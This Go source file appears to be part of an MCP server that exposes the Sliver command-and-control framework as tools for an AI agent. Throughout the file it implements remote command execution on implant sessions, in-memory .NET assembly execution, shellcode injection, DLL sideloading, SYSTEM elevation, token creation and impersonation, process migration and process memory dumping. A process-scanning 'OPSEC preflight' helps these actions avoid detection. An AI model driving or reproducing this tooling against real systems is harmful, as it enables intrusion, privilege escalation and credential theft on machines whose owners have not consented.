package mcpserver

import (
	"context"
	"errors"
	"fmt"
	"os"
	"strings"

	"github.com/Ch1ngg/sliver-mcp/internal/opsec"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/rpcpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/google/shlex"
	"github.com/modelcontextprotocol/go-sdk/mcp"
)

type executeInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	Exe       string `json:"exe" jsonschema:"executable or command"`
	Args      string `json:"args,omitempty" jsonschema:"shell-like argument string"`
}

type executeAssemblyInput struct {
	SessionID    string `json:"session_id" jsonschema:"active session ID"`
	AssemblyPath string `json:"assembly_path" jsonschema:"local .NET assembly path"`
	Args         string `json:"args,omitempty" jsonschema:"assembly argument string"`
	Process      string `json:"process,omitempty" jsonschema:"host process"`
	IsDLL        bool   `json:"is_dll,omitempty" jsonschema:"load the assembly as a DLL"`
}

type executeShellcodeInput struct {
	SessionID     string `json:"session_id" jsonschema:"active session ID"`
	ShellcodePath string `json:"shellcode_path" jsonschema:"local raw shellcode path"`
	RWXPages      bool   `json:"rwx_pages,omitempty" jsonschema:"use RWX memory pages"`
	PID           uint32 `json:"pid,omitempty" jsonschema:"target process ID, or zero to spawn"`
}

type sideloadInput struct {
	SessionID  string `json:"session_id" jsonschema:"active session ID"`
	DLLPath    string `json:"dll_path" jsonschema:"local DLL path"`
	EntryPoint string `json:"entry_point,omitempty" jsonschema:"export to invoke"`
	Args       string `json:"args,omitempty" jsonschema:"entry point arguments"`
	Process    string `json:"process,omitempty" jsonschema:"host process"`
}

type getSystemInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	Process   string `json:"process,omitempty" jsonschema:"host process"`
}

type makeTokenInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	Username  string `json:"username" jsonschema:"token username"`
	Password  string `json:"password" jsonschema:"token password"`
	Domain    string `json:"domain,omitempty" jsonschema:"domain, default local machine"`
}

type runAsInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	Username  string `json:"username" jsonschema:"run-as username"`
	Password  string `json:"password" jsonschema:"run-as password"`
	Exe       string `json:"exe" jsonschema:"executable"`
	Args      string `json:"args,omitempty" jsonschema:"shell-like arguments"`
	Domain    string `json:"domain,omitempty" jsonschema:"domain, default local machine"`
}

type impersonateInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	Username  string `json:"username" jsonschema:"Windows user to impersonate"`
}

type migrateInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	PID       uint32 `json:"pid" jsonschema:"destination process ID"`
}

type terminateProcessInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	PID       int32  `json:"pid" jsonschema:"process ID to terminate"`
	Force     bool   `json:"force,omitempty" jsonschema:"force termination"`
}

type processDumpInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
	PID       int32  `json:"pid" jsonschema:"process ID to dump"`
	SaveTo    string `json:"save_to,omitempty" jsonschema:"dump output path relative to the server work directory"`
}

func sessionRequest(id string) *commonpb.Request { return &commonpb.Request{SessionID: id} }

func embeddedResponseError(response *commonpb.Response, rpcErr error) error {
	if rpcErr != nil {
		return rpcErr
	}
	if response != nil && response.Err != "" {
		return errors.New(response.Err)
	}
	return nil
}

func splitArguments(raw string) ([]string, error) {
	if raw == "" {
		return []string{}, nil
	}
	args, err := shlex.Split(raw)
	if err != nil {
		return nil, fmt.Errorf("parse arguments: %w", err)
	}
	return args, nil
}

func readLocalBinary(path, description string) ([]byte, *mcp.CallToolResult) {
	if err := validateRequired(path, description); err != nil {
		return nil, errorResult(err)
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, errorResult(fmt.Errorf("read local %s %s: %w", description, path, err))
	}
	return data, nil
}

func withOPSECWarning(warning, text string) string {
	if warning != "" {
		return warning + "\n\n" + text
	}
	return text
}

func (s *Service) opsecPreflight(ctx context.Context, sessionID, tool string) (string, *mcp.CallToolResult) {
	if err := validateRequired(sessionID, "session_id"); err != nil {
		return "", errorResult(err)
	}
	mode := opsec.Mode()
	if mode == "silent" || !opsec.HighRisk(tool) {
		return "", nil
	}
	var processes *sliverpb.Ps
	err := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		processes, err = rpc.Ps(ctx, &sliverpb.PsReq{Request: sessionRequest(sessionID)})
		return err
	})
	if err != nil {
		return "", errorResult(fmt.Errorf("OPSEC process scan failed: %w", err))
	}
	if processes == nil {
		return "", errorResult(fmt.Errorf("OPSEC process scan returned no response"))
	}
	if processes.Response != nil && processes.Response.Err != "" {
		return "", errorResult(errors.New(processes.Response.Err))
	}
	names := make([]string, 0, len(processes.Processes))
	for _, process := range processes.Processes {
		if process != nil {
			names = append(names, process.Executable)
		}
	}
	decision := opsec.Evaluate(tool, names, mode)
	if decision.Blocked {
		return decision.Warning, textResult(decision.Warning, true)
	}
	return decision.Warning, nil
}

type executeStatusError struct {
	Status uint32
	Stdout string
	Stderr string
}

func (e *executeStatusError) Error() string {
	message := fmt.Sprintf("command exited with status %d", e.Status)
	if e.Stdout != "" {
		message += "\n[stdout]\n" + e.Stdout
	}
	if e.Stderr != "" {
		message += "\n[stderr]\n" + e.Stderr
	}
	return message
}

func (s *Service) executeOnSession(ctx context.Context, sessionID, exe string, args []string) (string, error) {
	result, err := s.executeBytes(ctx, sessionID, exe, args)
	if err != nil {
		return "", err
	}
	stdout, stdoutErr := s.decodeConsoleOutput(ctx, sessionID, result.Stdout)
	stderr, stderrErr := s.decodeConsoleOutput(ctx, sessionID, result.Stderr)
	if err := errors.Join(stdoutErr, stderrErr); err != nil {
		if result.Status != 0 {
			return "", fmt.Errorf("command exited with status %d; decode output: %w", result.Status, err)
		}
		return "", err
	}
	if result.Status != 0 {
		return "", &executeStatusError{Status: result.Status, Stdout: stdout, Stderr: stderr}
	}
	var parts []string
	if stdout != "" {
		parts = append(parts, stdout)
	}
	if stderr != "" {
		parts = append(parts, stderr)
	}
	return strings.Join(parts, "\n"), nil
}

func (s *Service) execute(ctx context.Context, _ *mcp.CallToolRequest, input executeInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	if err := validateRequired(input.Exe, "exe"); err != nil {
		return errorResult(err), nil, nil
	}
	args, err := splitArguments(input.Args)
	if err != nil {
		return errorResult(err), nil, nil
	}
	result, err := s.executeBytes(ctx, input.SessionID, input.Exe, args)
	if err != nil {
		return errorResult(err), nil, nil
	}
	stdout, stdoutErr := s.decodeConsoleOutput(ctx, input.SessionID, result.Stdout)
	stderr, stderrErr := s.decodeConsoleOutput(ctx, input.SessionID, result.Stderr)
	if err := errors.Join(stdoutErr, stderrErr); err != nil {
		return errorResult(err), nil, nil
	}
	var parts []string
	if stdout != "" {
		parts = append(parts, "[stdout]\n"+stdout)
	}
	if stderr != "" {
		parts = append(parts, "[stderr]\n"+stderr)
	}
	if len(parts) == 0 {
		return textResult("(command returned no output)", false), nil, nil
	}
	return textResult(strings.Join(parts, "\n"), false), nil, nil
}

const defaultWindowsHostProcess = `c:\windows\system32\notepad.exe`

func windowsHostProcess(process string) string {
	if process == "" {
		return defaultWindowsHostProcess
	}
	return process
}

func (s *Service) executeAssembly(ctx context.Context, _ *mcp.CallToolRequest, input executeAssemblyInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	data, failure := readLocalBinary(input.AssemblyPath, "assembly_path")
	if failure != nil {
		return failure, nil, nil
	}
	args, err := splitArguments(input.Args)
	if err != nil {
		return errorResult(err), nil, nil
	}
	warning, blocked := s.opsecPreflight(ctx, input.SessionID, "sliver_execute_assembly")
	if blocked != nil {
		return blocked, nil, nil
	}
	var result *sliverpb.ExecuteAssembly
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.ExecuteAssembly(ctx, &sliverpb.ExecuteAssemblyReq{Assembly: data, Arguments: args, Process: windowsHostProcess(input.Process), IsDLL: input.IsDLL, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("execute assembly returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	output, err := s.decodeConsoleOutput(ctx, input.SessionID, result.Output)
	if err != nil {
		return errorResult(err), nil, nil
	}
	if output == "" {
		output = "(assembly returned no output)"
	}
	return textResult(withOPSECWarning(warning, output), false), nil, nil
}

func (s *Service) executeShellcode(ctx context.Context, _ *mcp.CallToolRequest, input executeShellcodeInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	data, failure := readLocalBinary(input.ShellcodePath, "shellcode_path")
	if failure != nil {
		return failure, nil, nil
	}
	warning, blocked := s.opsecPreflight(ctx, input.SessionID, "sliver_execute_shellcode")
	if blocked != nil {
		return blocked, nil, nil
	}
	var result *sliverpb.Task
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.Task(ctx, &sliverpb.TaskReq{Data: data, RWXPages: input.RWXPages, Pid: input.PID, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("execute shellcode returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	pid := any("(new process)")
	if input.PID != 0 {
		pid = input.PID
	}
	return jsonResult(struct {
		OPSECWarning string `json:"opsec_warning,omitempty"`
		Status       string `json:"status"`
		Size         int    `json:"size"`
		PID          any    `json:"pid"`
	}{OPSECWarning: warning, Status: "injected", Size: len(data), PID: pid}), nil, nil
}

func (s *Service) sideload(ctx context.Context, _ *mcp.CallToolRequest, input sideloadInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	data, failure := readLocalBinary(input.DLLPath, "dll_path")
	if failure != nil {
		return failure, nil, nil
	}
	args, err := splitArguments(input.Args)
	if err != nil {
		return errorResult(err), nil, nil
	}
	warning, blocked := s.opsecPreflight(ctx, input.SessionID, "sliver_sideload")
	if blocked != nil {
		return blocked, nil, nil
	}
	var result *sliverpb.Sideload
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.Sideload(ctx, &sliverpb.SideloadReq{Data: data, ProcessName: windowsHostProcess(input.Process), Args: args, EntryPoint: input.EntryPoint, Kill: true, IsDLL: true, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("sideload returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	output := result.Result
	if output == "" {
		output = "(sideload returned no output)"
	}
	return textResult(withOPSECWarning(warning, output), false), nil, nil
}

func (s *Service) implantConfigForSession(ctx context.Context, sessionID string) (*clientpb.Session, *clientpb.ImplantConfig, error) {
	var inventory *clientpb.Sessions
	err := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		inventory, err = rpc.GetSessions(ctx, &commonpb.Empty{})
		return err
	})
	if err != nil {
		return nil, nil, err
	}
	var session *clientpb.Session
	if inventory != nil {
		for _, candidate := range inventory.Sessions {
			if candidate.ID == sessionID {
				session = candidate
				break
			}
		}
	}
	if session == nil {
		return nil, nil, fmt.Errorf("Session not found")
	}
	if session.ActiveC2 == "" {
		return nil, nil, fmt.Errorf("No ActiveC2 URL on session. Cannot build an implant config without a valid C2 endpoint.")
	}
	goos, goarch := session.OS, session.Arch
	if goos == "" {
		goos = "windows"
	}
	if goarch == "" {
		goarch = "amd64"
	}
	config := &clientpb.ImplantConfig{
		GOOS: goos, GOARCH: goarch, C2: []*clientpb.ImplantC2{{URL: session.ActiveC2}},
		Format: clientpb.OutputFormat_SHELLCODE, IsShellcode: true, HTTPC2ConfigName: "default",
	}
	return session, config, nil
}

func (s *Service) getSystem(ctx context.Context, _ *mcp.CallToolRequest, input getSystemInput) (*mcp.CallToolResult, any, error) {
	warning, blocked := s.opsecPreflight(ctx, input.SessionID, "sliver_get_system")
	if blocked != nil {
		return blocked, nil, nil
	}
	_, config, err := s.implantConfigForSession(ctx, input.SessionID)
	if err != nil {
		return errorResult(err), nil, nil
	}
	var result *sliverpb.GetSystem
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.GetSystem(ctx, &clientpb.GetSystemReq{HostingProcess: windowsHostProcess(input.Process), Config: config, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("get system returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	return textResult(withOPSECWarning(warning, "Elevated to SYSTEM successfully."), false), nil, nil
}

func (s *Service) makeToken(ctx context.Context, _ *mcp.CallToolRequest, input makeTokenInput) (*mcp.CallToolResult, any, error) {
	warning, blocked := s.opsecPreflight(ctx, input.SessionID, "sliver_make_token")
	if blocked != nil {
		return blocked, nil, nil
	}
	if err := validateRequired(input.Username, "username"); err != nil {
		return errorResult(err), nil, nil
	}
	if input.Domain == "" {
		input.Domain = "."
	}
	var result *sliverpb.MakeToken
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.MakeToken(ctx, &sliverpb.MakeTokenReq{Username: input.Username, Password: input.Password, Domain: input.Domain, LogonType: 9, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("make token returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	return textResult(withOPSECWarning(warning, fmt.Sprintf("Token created for %s\\%s on session %s.", input.Domain, input.Username, input.SessionID)), false), nil, nil
}

func (s *Service) runAs(ctx context.Context, _ *mcp.CallToolRequest, input runAsInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	if err := validateRequired(input.Username, "username"); err != nil {
		return errorResult(err), nil, nil
	}
	if err := validateRequired(input.Exe, "exe"); err != nil {
		return errorResult(err), nil, nil
	}
	if input.Domain == "" {
		input.Domain = "."
	}
	var result *sliverpb.RunAs
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.RunAs(ctx, &sliverpb.RunAsReq{Username: input.Username, ProcessName: input.Exe, Args: input.Args, Domain: input.Domain, Password: input.Password, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("run as returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	if result.Output == "" {
		return textResult("(run_as completed, no output returned)", false), nil, nil
	}
	return textResult(result.Output, false), nil, nil
}

func (s *Service) impersonate(ctx context.Context, _ *mcp.CallToolRequest, input impersonateInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	if err := validateRequired(input.Username, "username"); err != nil {
		return errorResult(err), nil, nil
	}
	var result *sliverpb.Impersonate
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.Impersonate(ctx, &sliverpb.ImpersonateReq{Username: input.Username, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("impersonate returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	return textResult(fmt.Sprintf("Now impersonating %s on session %s.", input.Username, input.SessionID), false), nil, nil
}

func (s *Service) revertToSelf(ctx context.Context, _ *mcp.CallToolRequest, input sessionIDInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	var result *sliverpb.RevToSelf
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.RevToSelf(ctx, &sliverpb.RevToSelfReq{Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("revert to self returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	return textResult(fmt.Sprintf("Reverted to original token on session %s.", input.SessionID), false), nil, nil
}

func (s *Service) migrate(ctx context.Context, _ *mcp.CallToolRequest, input migrateInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	if input.PID == 0 {
		return errorResult(fmt.Errorf("pid must be greater than zero")), nil, nil
	}
	warning, blocked := s.opsecPreflight(ctx, input.SessionID, "sliver_migrate")
	if blocked != nil {
		return blocked, nil, nil
	}
	session, config, err := s.implantConfigForSession(ctx, input.SessionID)
	if err != nil {
		return errorResult(err), nil, nil
	}
	var result *sliverpb.Migrate
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.Migrate(ctx, &clientpb.MigrateReq{Pid: input.PID, Config: config, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("migrate returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	if !result.Success {
		return errorResult(fmt.Errorf("migration to PID %d was unsuccessful", input.PID)), nil, nil
	}
	return jsonResult(struct {
		OPSECWarning string `json:"opsec_warning,omitempty"`
		Status       string `json:"status"`
		OldSession   string `json:"old_session"`
		TargetPID    uint32 `json:"target_pid"`
		C2URL        string `json:"c2_url"`
		Note         string `json:"note"`
	}{OPSECWarning: warning, Status: "migrated", OldSession: input.SessionID, TargetPID: input.PID, C2URL: session.ActiveC2, Note: "A new session should appear shortly from the target process."}), nil, nil
}

func (s *Service) terminateProcess(ctx context.Context, _ *mcp.CallToolRequest, input terminateProcessInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	var result *sliverpb.Terminate
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.Terminate(ctx, &sliverpb.TerminateReq{Pid: input.PID, Force: input.Force, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("terminate returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	return textResult(fmt.Sprintf("Process %d terminated on session %s.", input.PID, input.SessionID), false), nil, nil
}

func (s *Service) processDump(ctx context.Context, _ *mcp.CallToolRequest, input processDumpInput) (*mcp.CallToolResult, any, error) {
	warning, blocked := s.opsecPreflight(ctx, input.SessionID, "sliver_process_dump")
	if blocked != nil {
		return blocked, nil, nil
	}
	var result *sliverpb.ProcessDump
	rpcErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.ProcessDump(ctx, &sliverpb.ProcessDumpReq{Pid: input.PID, Request: sessionRequest(input.SessionID)})
		return err
	})
	if rpcErr != nil {
		return errorResult(rpcErr), nil, nil
	}
	if result == nil {
		return errorResult(fmt.Errorf("process dump returned no response")), nil, nil
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return errorResult(err), nil, nil
	}
	if len(result.Data) == 0 {
		return textResult(withOPSECWarning(warning, fmt.Sprintf("Process dump for PID %d returned no data.", input.PID)), false), nil, nil
	}
	path, err := s.writeArtifact(input.SaveTo, "procdump.dmp", result.Data)
	if err != nil {
		return errorResult(err), nil, nil
	}
	return jsonResult(struct {
		OPSECWarning string `json:"opsec_warning,omitempty"`
		Status       string `json:"status"`
		PID          int32  `json:"pid"`
		SavePath     string `json:"save_path"`
		SizeBytes    int    `json:"size_bytes"`
	}{OPSECWarning: warning, Status: "dumped", PID: input.PID, SavePath: path, SizeBytes: len(result.Data)}), nil, nil
}

func (s *Service) registerExecutionTools() {
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_execute", Description: "Execute a command with captured output."}, s.execute)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_execute_assembly", Description: "Execute a local .NET assembly in memory with OPSEC preflight."}, s.executeAssembly)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_execute_shellcode", Description: "Inject local shellcode with OPSEC preflight."}, s.executeShellcode)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_sideload", Description: "Sideload a local DLL with OPSEC preflight."}, s.sideload)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_execute_bof", Description: "Execute a local BOF object with packed arguments and OPSEC preflight."}, s.executeBOF)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_get_system", Description: "Attempt SYSTEM elevation with OPSEC preflight."}, s.getSystem)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_make_token", Description: "Create a Windows logon token with OPSEC preflight."}, s.makeToken)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_run_as", Description: "Execute a command as another user."}, s.runAs)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_impersonate", Description: "Impersonate a Windows user token."}, s.impersonate)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_revert_to_self", Description: "Revert to the original Windows token."}, s.revertToSelf)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_migrate", Description: "Migrate to another process using a generated implant config and OPSEC preflight."}, s.migrate)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_terminate_process", Description: "Terminate a remote process."}, s.terminateProcess)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_process_dump", Description: "Dump process memory to a private local file with OPSEC preflight."}, s.processDump)
}
